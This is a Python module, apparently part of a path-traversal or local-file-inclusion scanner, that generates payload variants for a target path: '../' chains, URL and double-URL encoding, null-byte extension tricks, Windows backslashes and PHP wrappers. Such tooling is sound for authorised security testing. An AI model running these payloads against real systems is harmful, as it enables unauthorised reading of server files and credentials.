from __future__ import annotations

from typing import List, Optional, Tuple

from .payloads import PHP_WRAPPERS
from .encodings import ENCODINGS

# ─── PAYLOAD GENERATOR ────────────────────────────────────────
PayloadTuple = Tuple[str, str, int, str]  # (payload, enc_name, depth, orig_path)

def generate_payloads(
    path: str,
    max_traversal: int = 10,
    encodings: Optional[List[str]] = None,
    wrappers: bool = False,
) -> List[PayloadTuple]:
    """
    Generate all traversal + encoding variants for one path.
    Deduplicates to avoid redundant requests.
    """
    if encodings is None:
        encodings = ["none", "url", "double_url", "null_byte"]

    base = path.lstrip("/")
    payloads: List[PayloadTuple] = []
    seen: set = set()

    def _add(p: str, enc: str, depth: int, orig: str) -> None:
        if p not in seen:
            seen.add(p)
            payloads.append((p, enc, depth, orig))

    for depth in range(0, max_traversal + 1):
        prefix  = "../" * depth
        raw     = prefix + base
        win_raw = prefix.replace("/", "\\") + base.replace("/", "\\")

        for enc_name in encodings:
            enc_fn = ENCODINGS.get(enc_name, ENCODINGS["none"])
            _add(enc_fn(raw), enc_name, depth, path)

        # Windows backslash variant (depth > 0 only — flat path makes no sense)
        if depth > 0:
            _add(win_raw, "backslash", depth, path)

        # Extra null-byte extension tricks (only when null_byte encoding selected)
        if "null_byte" in encodings:
            _add(raw + "%00.php",  "null_byte+ext",  depth, path)
            _add(raw + "%00.html", "null_byte+html", depth, path)

        # Absolute path (depth=0 only)
        if depth == 0:
            _add(path, "absolute", 0, path)

    # Wrappers are added once by the caller (not per-path) to avoid duplicates
    if wrappers:
        for w in PHP_WRAPPERS:
            _add(w, "php_wrapper", 0, w)

    return payloads

